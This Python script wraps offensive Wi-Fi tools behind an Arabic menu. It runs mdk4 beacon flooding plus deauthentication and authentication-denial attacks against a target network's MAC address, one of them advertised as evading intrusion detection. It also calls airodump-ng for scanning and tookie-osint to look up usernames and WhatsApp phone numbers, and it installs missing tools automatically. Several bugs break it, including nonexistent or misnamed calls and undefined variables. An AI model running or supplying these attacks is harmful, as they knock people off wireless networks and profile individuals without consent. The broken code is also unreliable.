from subprocess import run
import shutil as sh
import os

run(f"clear" , shell=True)

#الشعار 
print("  __ _ _ __ ___  __ _| | __ _ _ __  ")
print(" / _` | '__/ __|/ _` | |/ _` | '_ \\ ")
print("| (_| | |  \\__ \\ (_| | | (_| | | | |")
print(" \\__,_|_|  |___/\\__,_|_|\\__,_|_| |_|")

# Check for sudo or doas 

if sh.which("sudo") != None:
    run_as_su = "sudo"
elif sh.which("doas") != None:
    run_as_su = "doas"
elif sh.which("please") != None:
    run_as_su = "please"
else:
    if os.getuuid() != 0:
        input("\n" + "Please Run This Script as Root")
        exit(123)
    else:
        print("\n")


def main(choice):
    input = str(choice)

    match inp:
        case "1":
            run(f"{run_as_su} mdk4 wlp4s0mon b -h -c 1,6,11 -s 100" , shell=True)
        case "2":
            print("أحصل على عنوان الـ MAC الخاص بالشبكة باستخدام الخيار 5")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة>> ")
            run(f"{run_as_su} mdk4 wlp4s0mon d -B {adrs} -x -c 1,6,11:100" , shell=True  )
        case "3":
            print("أحصل على عنوان الـ MAC الخاص بالشبكة باستخدام الخيار 5")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة>> ")
            run(f"{run_as_su} mdk4 wlp4s0mon d -B {adrs} -c 1,6,11:100" , shell=True)
        case "4":
            print("أحصل على عنوان الـ MAC الخاص بالشبكة باستخدام الخيار 5")
            adrs = input("أدخل عنوان MAC للشبكة المستهدفة>> ")
            run(f"{run_as_su} mdk4 wlp4s0mon a -a {adrs} -s 500" , shell=True)
        case "5":
            run(f"{run_as_su} airodump-ng wlp4s0mon" , shell=True)
        case "6":
            osint()
        case "0":
            airmon()
        case "99":
            print("إلى اللقاء🫡👋")
            exit()

def osint():
    #الخيارات
    run(f"clear" , shell=True)
    print("\n")
    print("1:البحث عن يوزر")
    print("2:البحث عن أسماء مستخدمين موجودين في ملف")
    print("3:البحث عن رقم هاتف في الواتساب")
    input_osint = input("إختر:")

    #الجمل الشرطية
    match input_osint:
        case "1":
            user = input("أدخل اليوزر الذي تريد البحث عنه:")
            run(f"{run_as_su} tookie-osint -u {user}" , shell=True)
        case "2":
            print("يجب أن تكون أسماء المستخدمين في الملف كل واحد في سطر!")
            file = input("أدخل مسار الملف الذي يحتوي على أسماء المستخدمين:")
            run(f"tookie-osint -U {file}" , shell=True)    
        case "3":
            number = input("أدخل رقم الهاتف المراد البحث عنه:")
            run(f"tookie-osint -u {number} -W" , shell=True)

def airmon():
    if airmon_active == False:
        run(f"{run_as_su} airmon-ng start wlp4s0" , shell=True)
        airmon_active = True
    else :
        run(f"{run_as_su} airmon-ng stop wlp4s0mon" , shell=True)
        airmon_active = False

def check_tools():
    print("التحقق من الأدوات...")

    aircrack = sh.which('aircrack-ng')
    mdk4 = sh.which('mdk4')
    tookie_osint = sh.which('tookie-osint')

    check_apt = sh.which('apt') # debian package manager
    check_dnf = sh.which('dnf') # fedora package manager
    check_pacman = sh.which('pacman') # arch package manager
    check_apk = sh.which('apk') # alpine package manager

    if check_apk != None:
        pkg_man = "apk"
    elif check_apt != None:
        pkg_man = "apt"
    elif check_dnf != None:
        pkg_man = "dnf"
    elif check_pacman != None:
        pkg_man = "pacman"
    else:
        pkg_man = "source"

    if aircrack == None:
        print("aircrack غير مثبت")
        print("سيتم تثبيتها تلقائيا")

        match pkg_man :
            case "apk":
                run(f"{run_as_su} apk add aircrack-ng" , shell=True)
            case "apt":
                run(f"{run_as_su} apt install aircrack-ng -y" , shell=True)
            case "dnf":
                run(f"{run_as_su} dnf install aircrack-ng" , shell=True)
            case "pacman":
                run(f"{run_as_su} pacman -Sy aircrack-ng" , shell=True)
            case "source":
                run(f"xdg-open 'https://github.com/aircrack-ng/aircrack-ng'" , shell=True)
    else:
        aircrack_check = True
    
    if mdk4 == None:
        print("mdk4 غير مثبت")
        print("سيتم تثبيتها تلقائيا")
        match pkg_man :
            case "apk":
                run(f"git clone https://github.com/aircrack-ng/mdk4" , shell=True)
                run(f"cd mdk4" , shell=True)
                run(f"make" , shell=True)
                run(f"{run_as_su} make install" , shell=True)
            case "apt":
                run(f"{run_as_su} apt install mkd4 -y" , shell=True)
            case "dnf":
                run(f"git clone https://github.com/aircrack-ng/mdk4" , shell=True)
                run(f"cd mdk4" , shell=True)
                run(f"make" , shell=True)
                run(f"{run_as_su} make install" , shell=True)
            case "pacman":
                run(f"{run_as_su} pacman -Sy mdk4" , shell=True)
            case "source":	 
                run(f"git clone https://github.com/aircrack-ng/mdk4" , shell=True)
                run(f"cd mdk4" , shell=True)
                run(f"make" , shell=True)
                run(f"{run_as_su} make install" , shell=True)
        mdk4 = True
    else:
        mdk4_check = True

    if tookie_osint == None:
        print("tookie-osint غير مثبت")
        print("سيتم تثبيتها تلقائيا")

        match pkg_man :
            case "apk":
                run(f"{run_as_su} apk add tookie_osint" , shell=True)
            case "apt":
                run(f"{run_as_su} apt install tookie_osint -y" , shell=True)
            case "dnf":
                run(f"{run_as_su} dnf install tookie_osint" , shell=True)
            case "pacman":
                run(f"{run_as_su} pacman -Sy tookie_osint" , shell=True)
            case "source":
                run(f"git clone https://github.com/alfredredbird/tookie-osint.git" , shell=True)
                run(f"cd tookie-osint" , shell=True)
                run(f"chmod +x install.sh" , shell=True)
                run(f"{run_as_su} ./install.sh" , shell=True)
        tookie_check = True
    else:
        tookie_check = True

    if mdk4_check == True and aircrack_check == True and tookie_check == True :
	    print("🎆كل الأدوات مثبت بنجاح")
    else:
        check_tools()

#التحقق من الأدوات
check_tools()

airmon_active = bool(False)

while True:
    #الخيارات
    print("\n")
    print("1:إنشاء شبكات وهمية")
    print("2:هجوم احترافي مع تجنب كشف أنظمة الحماية (IDS)")
    print("3:تنفيذ هجوم فصل مع التبديل بين القنوات 1 و 6 و 11")
    print("4:هجوم حجب المصادقة")
    print("5:عرض الشبكات ومعلومات مثل MAC address")
    print("6:البحث بأداة tookie-osint")
    print("==========================================================")
    print("0:تشغيل/إيقاف وضع المونيتر مود")
    print("99:exit")
    print("==========================================================")

    #الإدخال  
    inp = input("إختر:")
    main(inp)
